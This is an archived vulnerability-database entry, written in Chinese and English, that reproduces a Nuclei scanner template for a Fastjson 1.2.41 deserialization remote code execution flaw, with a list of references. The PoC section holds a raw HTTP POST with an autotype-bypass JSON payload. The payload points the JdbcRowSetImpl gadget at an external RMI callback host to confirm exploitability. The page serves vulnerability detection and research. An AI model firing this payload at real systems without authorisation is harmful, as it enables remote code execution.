---
title: 'fastjson-1-2-41-rce: Fastjson 1.2.41 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-41-rce.yaml
biupoc_url: https://poc.biu.life/ti/YVmufCFTNl9Lm16d4bfLZs4z5rn6T4aBHSJ2kbjJKCE8mb_sYIU8LbghOVjTLW-vikffe63wkc0A33_BQ-eOmyptPL5ukKsGUB4tVb5Plg
references:
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://s4e.io/tools/fastjson-1-2-41-rce-vulnerability-detection-scanner
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://security.snyk.io/package/maven/com.alibaba%3Afastjson/1.2.41
- https://www.cnblogs.com/0x28/p/14378502.html
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/cve-2022-25845-alibaba-fastjson-remote-code-execution-vulnerability
- https://cloud.tencent.com/developer/article/1957185
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-42-rce.yaml
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/ping-0day/templates/blob/main/fastjson-1-2-41-rce.yaml
---

# fastjson-1-2-41-rce: Fastjson 1.2.41 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YVmufCFTNl9Lm16d4bfLZs4z5rn6T4aBHSJ2kbjJKCE8mb_sYIU8LbghOVjTLW-vikffe63wkc0A33_BQ-eOmyptPL5ukKsGUB4tVb5Plg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.41 is susceptible to a deserialization remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-41-rce

info:
  name: Fastjson 1.2.41 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.41 is susceptible to a deserialization remote code execution vulnerability.
  reference:
    - https://github.com/tdtc7/qps/tree/4042cf76a969ccded5b30f0669f67c9e58d1cfd2/Fastjson
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
  tags: fastjson,rce,deserialization,oast,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"Lcom.sun.rowset.JdbcRowSetImpl",
           "dataSourceName":"rmi://{{interactsh-url}}/Exploit",
           "autoCommit":true
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: status
        negative: true
        status:
          - 200
# digest: 4a0a0047304502205afaeb4ab7775fb03cb34b76717d4ab5d2670d885e86e5f9fb735623a2e97eee022100bf5a439d91e6500b43ff5e9eee66dab2f90c7deb170667665c2170eb4e08142a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-41-rce-fastjson-1-2-41-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-41-rce-fastjson-1-2-41-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-41-rce.yaml
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://s4e.io/tools/fastjson-1-2-41-rce-vulnerability-detection-scanner
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://security.snyk.io/package/maven/com.alibaba%3Afastjson/1.2.41
- https://www.cnblogs.com/0x28/p/14378502.html
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/cve-2022-25845-alibaba-fastjson-remote-code-execution-vulnerability
- https://cloud.tencent.com/developer/article/1957185
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-42-rce.yaml
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/ping-0day/templates/blob/main/fastjson-1-2-41-rce.yaml
